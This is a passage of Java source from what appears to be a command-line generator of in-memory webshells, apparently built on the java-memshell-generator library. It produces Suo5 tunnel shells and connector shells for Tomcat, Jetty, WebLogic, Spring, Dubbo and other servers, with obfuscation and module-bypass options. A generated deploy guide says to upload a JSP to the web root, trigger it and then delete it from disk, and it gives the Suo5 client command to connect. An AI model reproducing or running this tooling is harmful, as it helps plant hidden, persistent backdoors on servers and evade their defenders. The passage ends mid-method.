        if (headerValue.length() > 512) {
            throw new IllegalArgumentException("invalid suo5_header_value: exceeds 512 chars");
        }
    }

    static CliResponse generateSuo5(CliRequest req) throws Exception {
        validateSuo5Options(req);
        validateGenerationOptions(req);
        String packer = normalizePacker(req.packer);
        Packer packerImplementation = "class".equals(packer)
                ? null
                : PackerRegistry.getInstance().get(packer);
        byte[] connectorBytes = loadConnectorBytes();
        String connectorSha = sha256Hex(connectorBytes);
        String expectedConnectorSha = loadConnectorSha256();
        if (expectedConnectorSha == null || expectedConnectorSha.isEmpty()) {
            throw new IllegalStateException("missing embedded connector.sha256 resource");
        }
        if (!expectedConnectorSha.equalsIgnoreCase(connectorSha)) {
            throw new IllegalStateException("embedded NoOneConnector.class sha256 mismatch");
        }
        String server = mapServer(req.container);
        String componentType = mapComponentType(req.container, req.component);
        Map<String, List<String>> tools = new MemShellGenerator().getShellTypeCatalog().asMap().get(server);
        List<String> suo5Types = tools == null ? null : tools.get("Suo5");
        if (suo5Types == null || !suo5Types.contains(componentType)) {
            throw new IllegalArgumentException("unsupported_combination container="
                    + canonicalContainer(req.container) + " component=" + canonicalComponent(req.component));
        }
        boolean jakarta = componentType.startsWith(ShellType.JAKARTA);
        int targetJdk = req.targetJdk <= 0 ? (jakarta ? 17 : 8) : req.targetJdk;
        int targetJreVersion = 44 + targetJdk;
        String urlPattern = normalizeUrlPattern(req.component, req.urlPattern);
        String customShellClassName = null;
        if (req.className != null && !req.className.trim().isEmpty()) {
            String trimmedClass = req.className.trim();
            if (!trimmedClass.matches("^[A-Za-z_$][A-Za-z0-9_$]*(\\.[A-Za-z_$][A-Za-z0-9_$]*)*$")) {
                throw new IllegalArgumentException("invalid class_name: must be a valid Java FQCN");
            }
            customShellClassName = trimmedClass;
        }
        String injectorClassName = null;
        if (packerImplementation != null && packerImplementation.requiresSpringExpressionPackage()) {
            injectorClassName = packerImplementation.generateSpringExpressionClassName();
        }
        String injectorHelperClassName = valueOrEmpty(req.injectorHelperClassName).trim();
        if (injectorHelperClassName.isEmpty()) injectorHelperClassName = null;
        boolean shrink = req.shrink == null || req.shrink.booleanValue();
        boolean debug = req.debug != null && req.debug.booleanValue();
        boolean bypassJavaModule = req.byPassJavaModule != null && req.byPassJavaModule.booleanValue();
        boolean lambdaSuffix = req.lambdaSuffix != null && req.lambdaSuffix.booleanValue();
        String effectiveServerVersion = valueOrEmpty(req.serverVersion).trim();
        if ("jetty".equals(canonicalContainer(req.container))
                && (ShellType.HANDLER.equals(componentType) || ShellType.JAKARTA_HANDLER.equals(componentType))
                && effectiveServerVersion.isEmpty()) {
            effectiveServerVersion = "7+";
        }
        ShellConfig.ShellConfigBuilder shellBuilder = ShellConfig.builder()
                .server(server)
                .serverVersion(effectiveServerVersion)
                .shellTool("Suo5")
                .shellType(componentType)
                .targetJreVersion(targetJreVersion)
                .shrink(shrink)
                .debug(debug)
                .byPassJavaModule(bypassJavaModule)
                .lambdaSuffix(lambdaSuffix);
        ProbeConfig probeConfig = buildProbeConfig(req);
        if (probeConfig != null) {
            shellBuilder.probe(probeConfig);
        }
        if (req.obfuscation != null && req.obfuscation.enabled
                && (packerImplementation == null || !packerImplementation.transportedAsSpelExpression())) {
            Map<String, Object> obfuscationOptions = new java.util.LinkedHashMap<>();
            shellBuilder.obfuscation(ObfuscationConfig.enabled(obfuscationOptions));
            shellBuilder.obfuscationScope(ObfuscationScope.valueOf(valueOrDefault(req.obfuscationScope, "ALL").toUpperCase(Locale.ROOT)));
        }
        ShellConfig config = shellBuilder.build();
        InjectorConfig.InjectorConfigBuilder injectorBuilder = InjectorConfig.builder()
                .urlPattern(urlPattern)
                .staticInitialize(req.staticInitialize != null && req.staticInitialize.booleanValue());
        if (customShellClassName != null) injectorBuilder.shellClassName(customShellClassName);
        if (injectorClassName != null) injectorBuilder.injectorClassName(injectorClassName);
        if (injectorHelperClassName != null) injectorBuilder.injectorHelperClassName(injectorHelperClassName);
        InjectorConfig injectorConfig = injectorBuilder.build();
        com.reajason.javaweb.memshell.shelltool.suo5.Suo5Config.Suo5ConfigBuilder<?, ?> suo5Builder =
                com.reajason.javaweb.memshell.shelltool.suo5.Suo5Config.builder();
        String headerName = valueOrEmpty(req.suo5HeaderName).trim();
        String headerValue = valueOrEmpty(req.suo5HeaderValue);
        if (!headerName.isEmpty()) suo5Builder.headerName(headerName);
        if (!headerValue.isEmpty()) suo5Builder.headerValue(headerValue);
        if (customShellClassName != null) suo5Builder.shellClassName(customShellClassName);
        com.reajason.javaweb.memshell.shelltool.suo5.Suo5Config suo5Config = suo5Builder.build();
        System.setProperty("memshell.plugins.dir", "/nonexistent-noone-disabled");
        MemShellResult result = new MemShellGenerator().generate(config, injectorConfig, suo5Config);
        String actualHeaderName = headerName.isEmpty() ? "User-Agent" : headerName;
        String actualHeaderValue = headerValue.isEmpty() ? "" : headerValue;
        if (result.getShellToolConfig() instanceof com.reajason.javaweb.memshell.shelltool.suo5.Suo5Config) {
            com.reajason.javaweb.memshell.shelltool.suo5.Suo5Config generated =
                    (com.reajason.javaweb.memshell.shelltool.suo5.Suo5Config) result.getShellToolConfig();
            if (generated.getHeaderName() != null && !generated.getHeaderName().isEmpty()) actualHeaderName = generated.getHeaderName();
            if (generated.getHeaderValue() != null) actualHeaderValue = generated.getHeaderValue();
        }
        CliResponse resp = new CliResponse();
        resp.connectorSha256 = connectorSha;
        resp.probe = buildProbeResult(result);
        resp.artifacts.add(buildArtifact(result, packer));
        resp.deployGuide = buildSuo5DeployGuide(req, componentType, targetJdk, packer, urlPattern, actualHeaderName, actualHeaderValue, result);
        resp.rollbackGuide = buildRollbackGuide(req, componentType, packer, result);
        return resp;
    }

    private static String buildSuo5DeployGuide(CliRequest req, String componentType, int targetJdk, String packer,
                                               String urlPattern, String headerName, String headerValue, MemShellResult result) {
        StringBuilder sb = new StringBuilder();
        sb.append("Target: ").append(req.container).append(" / ").append(componentType)
                .append(" (JDK ").append(targetJdk).append(")\n");
        sb.append("Shell Tool: Suo5 (Suo5 2.x client)\n");
        sb.append("Packer: ").append(packer).append("\n");
        sb.append("Shell Class: ").append(result.getShellClassName()).append("\n");
        sb.append("Injector Class: ").append(result.getInjectorClassName()).append("\n");
        String component = canonicalComponent(req.component);
        if ("filter".equals(component) || "jakarta_filter".equals(component)
                || "servlet".equals(component) || "jakarta_servlet".equals(component)
                || "spring_controller".equals(component) || "spring_jakarta_controller".equals(component)
                || "spring_webflux_handler_method".equals(component)
                || "spring_webflux_handler_function".equals(component)
                || "raw_websocket".equals(component) || "jakarta_raw_websocket".equals(component)
                || "websocket".equals(component) || "jakarta_websocket".equals(component)) {
            sb.append("URL Pattern: ").append(urlPattern).append("\n");
        }
        sb.append("Traffic Gate: HTTP Header ").append(headerName).append(": ").append(headerValue).append("\n");
        if ("User-Agent".equalsIgnoreCase(headerName)) {
            sb.append("Client: ./suo5 -t http://<target-url> --ua \"").append(headerValue).append("\"\n");
        } else {
            sb.append("Client: ./suo5 -t http://<target-url> -H \"").append(headerName).append(": ").append(headerValue).append("\"\n");
        }
        appendProbeGuideLine(sb, result);
        if ("jsp".equals(packer) || "JSP".equals(packer) || packer.contains("JSP")) {
            sb.append("Deploy: Upload the generated ").append(packer.contains("JSPX") ? ".jspx" : ".jsp")
                    .append(" into the web root and request it once via HTTP GET to register the in-memory Suo5 component, then remove the file from disk.");
        } else {
            appendDeployGuideSection(sb, packer, result.getInjectorClassName());
        }
        return sb.toString();
    }

    public static MemShellResult generateConnector(ShellConfig config, InjectorConfig injectorConfig,
                                                   NoOneConnectorToolConfig toolConfig) throws Exception {
        com.noone.javagen.injector.ExtendedServers.ensureRegistered();
        System.setProperty("memshell.plugins.dir", "/nonexistent-noone-disabled");
        MemShellResult result = new MemShellGenerator().generate(config, injectorConfig, toolConfig);
        if (config.isShrink()) {
            result.setInjectorBytes(ClassSignatureStripper.strip(result.getInjectorBytes()));
            result.refreshDerivedFields();
        }
        return result;
    }

    private static String mapServer(String container) {
        if (container == null) {
            throw new IllegalArgumentException("container is required");
        }
        com.noone.javagen.injector.ExtendedServers.ensureRegistered();
        String requested = normalizeServerName(container);
        MemShellGenerator generator = new MemShellGenerator();
        for (String serverName : generator.getSupportedServers()) {
            if (requested.equals(normalizeServerName(serverName))) {
                return serverName;
            }
        }
        throw new IllegalArgumentException("unsupported container: " + container);
    }

    private static String normalizeServerName(String value) {
        String normalized = value.trim().toLowerCase(Locale.ROOT).replaceAll("[^a-z0-9]", "");
        switch (normalized) {
            case "springmvc":
                return "springwebmvc";
            case "springwebflux":
                return "springwebflux";
            case "springcloudgateway":
            case "scg":
                return "springcloudgateway";
            case "xxljob":
            case "xxljobserver":
                return "xxljob";
            default:
                return normalized;
        }
    }

    private static String canonicalContainer(String value) {
        String normalized = valueOrEmpty(value).trim().toLowerCase(Locale.ROOT);
        String compact = normalized.replace("-", "").replace("_", "").replace(" ", "");
        if ("springmvc".equals(compact)) return "spring_mvc";
        if ("springwebflux".equals(compact)) return "spring_webflux";
        if ("springcloudgateway".equals(compact) || "scg".equals(compact)) return "spring_cloud_gateway";
        if ("xxljob".equals(compact)) return "xxljob";
        if ("dubbo".equals(compact)) return "dubbo";
        if ("grpc".equals(compact)) return "grpc";
        if ("quartz".equals(compact)) return "quartz";
        return normalized;
    }

    private static String mapComponentType(String container, String component) {
        if (component == null) {
            throw new IllegalArgumentException("component is required");
        }
        String c = canonicalContainer(container);
        String comp = canonicalComponent(component);
        if (!supportsComponent(c, comp)) {
            throw new IllegalArgumentException("unsupported component " + comp + " for " + c);
        }
        switch (comp) {
            case "filter":
                if ("spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("filter is not supported on " + c);
                }
                return ShellType.FILTER;
            case "jakarta_filter":
                if ("spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("jakarta_filter is not supported on " + c);
                }
                return ShellType.JAKARTA_FILTER;
            case "valve":
                return ShellType.VALVE;
            case "jakarta_valve":
                return ShellType.JAKARTA_VALVE;
            case "listener":
                if ("spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("listener is not supported on " + c);
                }
                return ShellType.LISTENER;
            case "jakarta_listener":
                if ("spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("jakarta_listener is not supported on " + c);
                }
                return ShellType.JAKARTA_LISTENER;
            case "servlet":
                if ("spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("servlet is not supported on " + c);
                }
                return ShellType.SERVLET;
            case "jakarta_servlet":
                if ("spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("jakarta_servlet is not supported on " + c);
                }
                return ShellType.JAKARTA_SERVLET;
            case "spring_interceptor":
                if (!"spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("spring_interceptor is only supported on spring_mvc");
                }
                return ShellType.SPRING_WEBMVC_INTERCEPTOR;
            case "spring_jakarta_interceptor":
                if (!"spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("spring_jakarta_interceptor is only supported on spring_mvc");
                }
                return ShellType.SPRING_WEBMVC_JAKARTA_INTERCEPTOR;
            case "spring_controller":
                if (!"spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("spring_controller is only supported on spring_mvc");
                }
                return ShellType.SPRING_WEBMVC_CONTROLLER_HANDLER;
            case "spring_jakarta_controller":
                if (!"spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("spring_jakarta_controller is only supported on spring_mvc");
                }
                return ShellType.SPRING_WEBMVC_JAKARTA_CONTROLLER_HANDLER;
            case "spring_webflux_filter":
                if (!"spring_webflux".equals(c)) {
                    throw new IllegalArgumentException("spring_webflux_filter is only supported on spring_webflux");
                }
                return ShellType.SPRING_WEBFLUX_WEB_FILTER;
            case "spring_webflux_netty_handler":
            case "xxljob_netty_handler":
                return ShellType.NETTY_HANDLER;
            case "spring_webflux_handler_method":
                if (!"spring_webflux".equals(c)) {
                    throw new IllegalArgumentException("spring_webflux_handler_method is only supported on spring_webflux");
                }
                return ShellType.SPRING_WEBFLUX_HANDLER_METHOD;
            case "spring_webflux_handler_function":
                if (!"spring_webflux".equals(c)) {
                    throw new IllegalArgumentException("spring_webflux_handler_function is only supported on spring_webflux");
                }
                return ShellType.SPRING_WEBFLUX_HANDLER_FUNCTION;
            case "customizer":
                if (!"jetty".equals(c)) {
                    throw new IllegalArgumentException("customizer is only supported on jetty");
                }
                return ShellType.CUSTOMIZER;
            case "agent_filter_chain":
                return ShellType.AGENT_FILTER_CHAIN;
            case "catalina_agent_context_valve":
                return ShellType.CATALINA_AGENT_CONTEXT_VALVE;
            case "jetty_agent_handler":
                if (!"jetty".equals(c)) {
                    throw new IllegalArgumentException("agent_handler is only supported on jetty");
                }
                return ShellType.JETTY_AGENT_HANDLER;
            case "undertow_agent_servlet_handler":
                if (!"undertow".equals(c)) {
                    throw new IllegalArgumentException("agent_servlet_handler is only supported on undertow");
                }
                return ShellType.UNDERTOW_AGENT_SERVLET_HANDLER;
            case "spring_agent_framework_servlet":
                if (!"spring_mvc".equals(c)) {
                    throw new IllegalArgumentException("framework_servlet is only supported on spring_mvc");
                }
                return ShellType.SPRING_WEBMVC_AGENT_FRAMEWORK_SERVLET;
            case "raw_websocket":
                return ShellType.RAW_WEBSOCKET;
            case "jakarta_raw_websocket":
                return ShellType.JAKARTA_RAW_WEBSOCKET;
            case "websocket":
                return ShellType.WEBSOCKET;
            case "jakarta_websocket":
                return ShellType.JAKARTA_WEBSOCKET;
            case "weblogic_agent_servlet_context":
                return ShellType.WEBLOGIC_AGENT_SERVLET_CONTEXT;
            case "was_agent_filter_manager":
                return ShellType.WAS_AGENT_FILTER_MANAGER;
            case "upgrade":
                return ShellType.UPGRADE;
            case "proxy_valve":
                return ShellType.PROXY_VALVE;
            case "jakarta_proxy_valve":
                return ShellType.JAKARTA_PROXY_VALVE;
            case "handler":
                return ShellType.HANDLER;
            case "jakarta_handler":
                return ShellType.JAKARTA_HANDLER;
            case "dubbo_filter":
                return com.noone.javagen.injector.ExtendedServers.SHELL_DUBBO_FILTER;
            case "triple_service":
                return com.noone.javagen.injector.ExtendedServers.SHELL_TRIPLE_SERVICE;
            case "dubbo_exporter":
                return com.noone.javagen.injector.ExtendedServers.SHELL_DUBBO_EXPORTER;
            case "dubbo_service":
                return com.noone.javagen.injector.ExtendedServers.SHELL_DUBBO_SERVICE;
            case "grpc_interceptor":
                return com.noone.javagen.injector.ExtendedServers.SHELL_GRPC_INTERCEPTOR;
            case "grpc_service":
                return com.noone.javagen.injector.ExtendedServers.SHELL_GRPC_SERVICE;
            case "scg_global_filter":
                return com.noone.javagen.injector.ExtendedServers.SHELL_SCG_GLOBAL_FILTER;
            case "xxljob_job_handler":
                return com.noone.javagen.injector.ExtendedServers.SHELL_XXLJOB_HANDLER;
            case "quartz_job":
                return com.noone.javagen.injector.ExtendedServers.SHELL_QUARTZ_JOB;
            default:
                throw new IllegalArgumentException("unsupported component: " + component);
        }
    }

    static String canonicalComponent(String component) {
        String comp = component.trim().toLowerCase(Locale.ROOT);
        switch (comp) {
            case "jakartafilter":
                return "jakarta_filter";
            case "jakartavalve":
                return "jakarta_valve";
            case "jakartalistener":
                return "jakarta_listener";
            case "jakartaservlet":
                return "jakarta_servlet";
            case "interceptor":
                return "spring_interceptor";
            case "jakartainterceptor":
            case "jakarta_interceptor":
            case "jakarta_spring_interceptor":
                return "spring_jakarta_interceptor";
            case "controller":
            case "controllerhandler":
            case "controller_handler":
                return "spring_controller";
            case "jakartacontroller":
            case "jakartacontrollerhandler":
            case "jakarta_controller":
            case "jakarta_controller_handler":
            case "jakarta_spring_controller":
                return "spring_jakarta_controller";
            case "webfilter":
            case "webflux_filter":
            case "web_filter":
            case "spring_webflux_web_filter":
                return "spring_webflux_filter";
            case "nettyhandler":
            case "webflux_netty_handler":
            case "netty_handler":
                return "spring_webflux_netty_handler";
            case "handlermethod":
            case "webflux_handler_method":
            case "handler_method":
                return "spring_webflux_handler_method";
            case "handlerfunction":
            case "webflux_handler_function":
            case "handler_function":
                return "spring_webflux_handler_function";
            case "xxljob_netty_handler":
                return "xxljob_netty_handler";
            case "agentfilterchain":
            case "filter_chain":
                return "agent_filter_chain";
            case "agentcontextvalve":
            case "context_valve":
                return "catalina_agent_context_valve";
            case "agenthandler":
            case "agent_handler":
                return "jetty_agent_handler";
            case "agentservlethandler":
            case "agent_servlet_handler":
            case "servlet_handler_agent":
                return "undertow_agent_servlet_handler";
            case "agentframeworkservlet":
            case "framework_servlet":
                return "spring_agent_framework_servlet";
            case "rawwebsocket":
                return "raw_websocket";
            case "jakartarawwebsocket":
                return "jakarta_raw_websocket";
            case "jakartawebsocket":
                return "jakarta_websocket";
            case "agentservletcontext":
            case "agent_servlet_context":
            case "weblogicagentservletcontext":
                return "weblogic_agent_servlet_context";
            case "agentfiltermanager":
            case "agent_filter_manager":
            case "wasagentfiltermanager":
                return "was_agent_filter_manager";
            case "proxyvalve":
                return "proxy_valve";
            case "jakartaproxyvalve":
                return "jakarta_proxy_valve";
            case "jakartahandler":
                return "jakarta_handler";
            case "dubbofilter":
                return "dubbo_filter";
            case "tripleservice":
            case "dubbo_triple":
                return "triple_service";
            case "dubboexporter":
                return "dubbo_exporter";
            case "dubboservice":
                return "dubbo_service";
            case "grpcinterceptor":
                return "grpc_interceptor";
            case "grpcservice":
                return "grpc_service";
            case "scgglobalfilter":
            case "global_filter":
                return "scg_global_filter";
            case "xxljob_handler":
            case "xxljobhandler":
            case "job_handler":
                return "xxljob_job_handler";
            case "quartzjob":
                return "quartz_job";
            default:
                return comp;
        }
    }

    private static boolean supportsComponent(String container, String component) {
        if ("spring_mvc".equals(container)) {
            return "spring_interceptor".equals(component) || "spring_jakarta_interceptor".equals(component)
                    || "spring_controller".equals(component) || "spring_jakarta_controller".equals(component)
                    || "spring_agent_framework_servlet".equals(component);
        }
        if ("spring_webflux".equals(container)) {
            return "spring_webflux_filter".equals(component) || "spring_webflux_netty_handler".equals(component)
                    || "spring_webflux_handler_method".equals(component)
                    || "spring_webflux_handler_function".equals(component)
                    || "scg_global_filter".equals(component);
        }
        if ("spring_cloud_gateway".equals(container)) {
            return "scg_global_filter".equals(component);
        }
        if ("dubbo".equals(container)) {
            return "dubbo_filter".equals(component) || "triple_service".equals(component)
                    || "dubbo_exporter".equals(component)
                    || "dubbo_service".equals(component);
        }
        if ("grpc".equals(container)) {
            return "grpc_interceptor".equals(component) || "grpc_service".equals(component);
        }
        if ("quartz".equals(container)) {
            return "quartz_job".equals(component);
        }
        if ("xxljob".equals(container)) {
            return "xxljob_netty_handler".equals(component) || "xxljob_job_handler".equals(component);
        }
        if ("tomcat".equals(container)) {
            return "filter".equals(component) || "jakarta_filter".equals(component)
                    || "valve".equals(component) || "jakarta_valve".equals(component)
                    || "proxy_valve".equals(component) || "jakarta_proxy_valve".equals(component)
                    || "listener".equals(component) || "jakarta_listener".equals(component)
                    || "servlet".equals(component) || "jakarta_servlet".equals(component)
                    || "upgrade".equals(component)
                    || "agent_filter_chain".equals(component)
                    || "catalina_agent_context_valve".equals(component)
                    || "websocket".equals(component) || "jakarta_websocket".equals(component)
                    || "raw_websocket".equals(component) || "jakarta_raw_websocket".equals(component);
        }
        if ("jetty".equals(container)) {
            return "filter".equals(component) || "jakarta_filter".equals(component)
                    || "listener".equals(component) || "jakarta_listener".equals(component)
                    || "servlet".equals(component) || "jakarta_servlet".equals(component)
                    || "handler".equals(component) || "jakarta_handler".equals(component)
                    || "customizer".equals(component) || "jetty_agent_handler".equals(component)
                    || "websocket".equals(component) || "jakarta_websocket".equals(component)
                    || "raw_websocket".equals(component) || "jakarta_raw_websocket".equals(component);
        }
        if ("jetty5".equals(container) || "resin2".equals(container)) {
            return "jetty5".equals(container) && ("filter".equals(component) || "listener".equals(component) || "servlet".equals(component))
                    || "resin2".equals(container) && ("filter".equals(component) || "servlet".equals(component));
        }
        if ("undertow".equals(container)) {
            return "filter".equals(component) || "jakarta_filter".equals(component)
                    || "listener".equals(component) || "jakarta_listener".equals(component)
                    || "servlet".equals(component) || "jakarta_servlet".equals(component)
                    || "undertow_agent_servlet_handler".equals(component)
                    || "websocket".equals(component) || "jakarta_websocket".equals(component)
                    || "raw_websocket".equals(component) || "jakarta_raw_websocket".equals(component);
        }
        if ("jboss".equals(container)) {
            return "listener".equals(component) || "filter".equals(component)
                    || "valve".equals(component) || "proxy_valve".equals(component)
                    || "agent_filter_chain".equals(component) || "catalina_agent_context_valve".equals(component)
                    || "raw_websocket".equals(component);
        }
        if ("resin".equals(container) || "apusic".equals(container)) {
            return "resin".equals(container)
                    ? "listener".equals(component) || "filter".equals(component) || "raw_websocket".equals(component)
                    || "servlet".equals(component) || "agent_filter_chain".equals(component)
                    : "listener".equals(component) || "filter".equals(component) || "servlet".equals(component)
                    || "agent_filter_chain".equals(component)
                    || "websocket".equals(component) || "raw_websocket".equals(component);
        }
        if ("websphere".equals(container)) {
            return "listener".equals(component) || "filter".equals(component) || "servlet".equals(component)
                    || "was_agent_filter_manager".equals(component)
                    || "websocket".equals(component) || "jakarta_websocket".equals(component)
                    || "raw_websocket".equals(component);
        }
        if ("weblogic".equals(container)) {
            return "listener".equals(component) || "jakarta_listener".equals(component)
                    || "filter".equals(component) || "jakarta_filter".equals(component)
                    || "servlet".equals(component) || "jakarta_servlet".equals(component)
                    || "weblogic_agent_servlet_context".equals(component)
                    || "websocket".equals(component) || "jakarta_websocket".equals(component)
                    || "raw_websocket".equals(component) || "jakarta_raw_websocket".equals(component);
        }
        if ("glassfish".equals(container) || "tongweb".equals(container)
                || "bes".equals(container) || "inforsuite".equals(container)) {
            return "listener".equals(component) || "jakarta_listener".equals(component)
                    || "filter".equals(component) || "jakarta_filter".equals(component)
                    || "valve".equals(component) || "jakarta_valve".equals(component)
                    || "agent_filter_chain".equals(component) || "catalina_agent_context_valve".equals(component)
                    || "websocket".equals(component) || "jakarta_websocket".equals(component)
                    || "raw_websocket".equals(component) || "jakarta_raw_websocket".equals(component);
        }
        return false;
    }

    private static boolean isRawWebSocketComponent(String component) {
        String comp = canonicalComponent(component);
        return "raw_websocket".equals(comp) || "jakarta_raw_websocket".equals(comp)
                || "websocket".equals(comp) || "jakarta_websocket".equals(comp);
    }

    private static boolean isStandaloneComponent(String component) {
        String comp = canonicalComponent(component);
        return "servlet".equals(comp) || "jakarta_servlet".equals(comp)
                || "spring_controller".equals(comp) || "spring_jakarta_controller".equals(comp);
    }

    private static String normalizeUrlPattern(String component, String urlPattern) {
        String comp = canonicalComponent(component);
        String pat = urlPattern == null ? "" : urlPattern.trim();
        if (isStandaloneComponent(comp)) {
            if (pat.isEmpty() || "/*".equals(pat)) {
                throw new IllegalArgumentException("url_pattern is required and cannot be /* for standalone component " + comp);
            }
            return pat.startsWith("/") ? pat : "/" + pat;
        }
        if ("spring_webflux_handler_method".equals(comp) || "spring_webflux_handler_function".equals(comp)
                || "raw_websocket".equals(comp) || "jakarta_raw_websocket".equals(comp)
                || "websocket".equals(comp) || "jakarta_websocket".equals(comp)) {
            if (pat.isEmpty() || "/*".equals(pat)) {
                return isRawWebSocketComponent(comp) ? "/ws" : "/healthz";
            }
            return pat.startsWith("/") ? pat : "/" + pat;
        }
        return pat.isEmpty() ? "/*" : pat;
    }

    private static boolean trafficProfileHasNonBodyMatch(CliRequest.TrafficProfile profile) {
        if (profile == null || profile.request == null || profile.request.match == null) {
            return false;
        }
        for (CliRequest.TrafficRule rule : profile.request.match) {
            if (rule == null || rule.location == null) {
                continue;
            }
            String loc = rule.location.trim().toLowerCase(Locale.ROOT);
            if ("header".equals(loc) || "query".equals(loc) || "cookie".equals(loc) || "path".equals(loc)) {
                return true;
            }
        }
        return false;
    }

    private static void validateTrafficMatch(String component, String mode, String name) {
        String comp = canonicalComponent(valueOrEmpty(component));
        boolean nativeDubbo = "dubbo_filter".equals(comp) || "dubbo_exporter".equals(comp)
                || "dubbo_service".equals(comp);
        boolean standalone = isStandaloneComponent(component);
        if ("none".equals(mode)) {
            if (!standalone) {
                throw new IllegalArgumentException("traffic_match.mode=none is only allowed for standalone components (servlet, jakarta_servlet, spring_controller, spring_jakarta_controller)");
            }
            return;
        }
        if (nativeDubbo && "req_param".equals(mode)) {
            throw new IllegalArgumentException("unsupported_combination traffic_match.mode=req_param component=" + comp);
        }
        if (!"header".equals(mode) && !"req_param".equals(mode)) {
            throw new IllegalArgumentException("unsupported traffic_match.mode: " + mode);
        }
        if (name == null || name.isEmpty()) {
            throw new IllegalArgumentException("traffic_match.name is required for mode " + mode);
        }
    }

    private static void validateCapabilityCombination(CliRequest req) {
        String container = canonicalContainer(req.container);
        String component = canonicalComponent(valueOrEmpty(req.component));
        String packer = normalizePacker(req.packer);
        if (!("tomcat".equals(container) || "spring_mvc".equals(container) || "spring_webflux".equals(container)
                || "spring_cloud_gateway".equals(container)
                || "jetty".equals(container) || "jetty5".equals(container) || "undertow".equals(container)
                || "jboss".equals(container) || "resin".equals(container) || "resin2".equals(container)
                || "weblogic".equals(container) || "websphere".equals(container) || "glassfish".equals(container)
                || "tongweb".equals(container) || "bes".equals(container) || "inforsuite".equals(container)
                || "apusic".equals(container) || "xxljob".equals(container)
                || "dubbo".equals(container) || "grpc".equals(container) || "quartz".equals(container))) {
            throw new IllegalArgumentException("unsupported_combination container=" + container);
        }
        if (!packer.matches("^[A-Za-z0-9]+$")) {
            throw new IllegalArgumentException("unsupported_combination packer=" + valueOrEmpty(req.packer));
        }
        if (req.targetJdk != 0 && req.targetJdk != 6 && req.targetJdk != 8
                && req.targetJdk != 11 && req.targetJdk != 17 && req.targetJdk != 21
                && req.targetJdk != 25) {
            throw new IllegalArgumentException("unsupported_combination target_jdk=" + req.targetJdk);
        }
        if (!supportsComponent(container, component)) {
            throw new IllegalArgumentException("unsupported_combination container=" + container + " component=" + component);
        }
        if (req.targetJdk == 6 && requiresJava8Runtime(container, component)) {
            throw new IllegalArgumentException("unsupported_combination target_jdk=6 container="
                    + container + " component=" + component);
        }
    }

    private static boolean requiresJava8Runtime(String container, String component) {
        if ("dubbo".equals(container) || "grpc".equals(container)
                || "spring_cloud_gateway".equals(container)
                || "xxljob".equals(container) || "quartz".equals(container)) {
            return true;
        }
        return "spring_webflux".equals(container) && "scg_global_filter".equals(component);
    }

    private static boolean isServletShellType(String component) {
        return "filter".equals(component) || "jakarta_filter".equals(component)
                || "listener".equals(component) || "jakarta_listener".equals(component)
                || "servlet".equals(component) || "jakarta_servlet".equals(component)
                || "valve".equals(component) || "jakarta_valve".equals(component)
                || "proxy_valve".equals(component) || "jakarta_proxy_valve".equals(component)
                || "upgrade".equals(component)
                || "handler".equals(component) || "jakarta_handler".equals(component)
                || "agent_filter_chain".equals(component) || "catalina_agent_context_valve".equals(component)
                || "websocket".equals(component) || "jakarta_websocket".equals(component)
                || "raw_websocket".equals(component) || "jakarta_raw_websocket".equals(component);
    }

    private static void validateGenerationOptions(CliRequest req) {
        String helper = valueOrEmpty(req.injectorHelperClassName).trim();
        if (!helper.isEmpty() && !helper.matches("^[A-Za-z_$][A-Za-z0-9_$]*(\\.[A-Za-z_$][A-Za-z0-9_$]*)*$")) {
            throw new IllegalArgumentException("invalid injector_helper_class_name: must be a valid Java FQCN");
        }
        if (req.obfuscationScope != null && !req.obfuscationScope.trim().isEmpty()) {
            try {
                ObfuscationScope.valueOf(req.obfuscationScope.trim().toUpperCase(Locale.ROOT));
            } catch (IllegalArgumentException ex) {
                throw new IllegalArgumentException("unsupported obfuscation_scope: " + req.obfuscationScope);
            }
        }
        if (req.serverVersion != null && req.serverVersion.length() > 128) {
            throw new IllegalArgumentException("server_version is too long");
        }
        validateProbeOptions(req);
    }

    private static void validateProbeOptions(CliRequest req) {
        if (req.probe == null || !req.probe.enabled) {
            return;
        }
        String container = canonicalContainer(req.container);
        String component = canonicalComponent(valueOrEmpty(req.component));
        if ("spring_webflux".equals(container) || "spring_cloud_gateway".equals(container)
                || "xxljob".equals(container) || "dubbo".equals(container)
                || "grpc".equals(container) || "quartz".equals(container)
                || component.contains("agent")) {
            throw new IllegalArgumentException("unsupported_combination probe unsupported for container="
                    + container + " component=" + component);
        }
        String method = valueOrDefault(req.probe.method, PROBE_METHOD_RESPONSE_BODY);
        if (!PROBE_METHOD_RESPONSE_BODY.equals(method) && !PROBE_METHOD_RESPONSE_HEADER.equals(method)) {
            throw new IllegalArgumentException("invalid probe.method: must be ResponseBody or ResponseHeader");
        }
        if (PROBE_METHOD_RESPONSE_HEADER.equals(method)) {
            String headerName = valueOrEmpty(req.probe.respHeaderName).trim();
            if (!headerName.isEmpty() && !PROBE_HEADER_NAME_PATTERN.matcher(headerName).matches()) {
                throw new IllegalArgumentException("invalid probe.resp_header_name: must be an HTTP header token");
            }
        }
    }

    private static ProbeConfig buildProbeConfig(CliRequest req) {
        if (req.probe == null || !req.probe.enabled) {
            return null;
        }
        ProbeMethod method = ProbeMethod.valueOf(valueOrDefault(req.probe.method, PROBE_METHOD_RESPONSE_BODY));
        ProbeConfig.ProbeConfigBuilder builder = ProbeConfig.builder()
                .probeMethod(method)
                .probeContent(ProbeContent.Bytecode);
        if (method == ProbeMethod.ResponseHeader) {
            String headerName = valueOrEmpty(req.probe.respHeaderName).trim();
            if (!headerName.isEmpty()) {
                builder.respHeaderName(headerName);
            }
        }
        return builder.build();
    }

    private static CliResponse.ProbeResult buildProbeResult(MemShellResult result) {
        ProbeConfig probe = result.getShellConfig().getProbe();
        if (probe == null) {
            return null;
        }
        ProbeMethod method = probe.getProbeMethod() == null ? ProbeMethod.ResponseBody : probe.getProbeMethod();
        CliResponse.ProbeResult probeResult = new CliResponse.ProbeResult();
        probeResult.enabled = true;
        probeResult.method = method.name();
        if (method == ProbeMethod.ResponseHeader) {
